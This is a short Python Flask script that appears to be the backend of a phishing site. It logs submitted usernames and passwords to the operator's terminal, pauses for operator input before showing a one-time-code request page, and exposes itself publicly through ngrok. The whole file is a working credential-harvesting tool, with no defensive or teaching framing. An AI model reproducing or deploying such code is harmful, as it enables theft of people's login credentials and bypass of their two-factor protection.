

import subprocess
from flask import Flask, request, render_template
import threading
import threading
import time

# app = Flask(__name__)
app = Flask(__name__)


@app.route("/", methods=["GET", "POST"])
def home():

    if request.method == "POST":
        username = request.form.get("username", "")
        password = request.form.get("password", "")

        print("\n========== NEW SUBMISSION ==========")
        print(f"Username: {username}")
        print(f"Password: {password}")
        print("====================================\n")

        return render_template("processing.html")

    return render_template("index.html")


@app.route("/process")
def process():

    print("\n[!] Waiting for terminal input...")

    choice = input("Continue? (yes/no): ").lower().strip()

    if choice == "":
        print("[+] Opening next page")
        return render_template("ask_otp.html")

    print("[!] Process discontinued")
    return render_template("processing.html")



if __name__ == "__main__":
    subprocess.Popen(["ngrok", "http", "5001"])
    app.run(host="127.0.0.1", port=5001)
    # time.sleep(4)
    # subprocess.run(["ngrok", "http", "5001"])
    # threading.Thread(target=ngrok).start()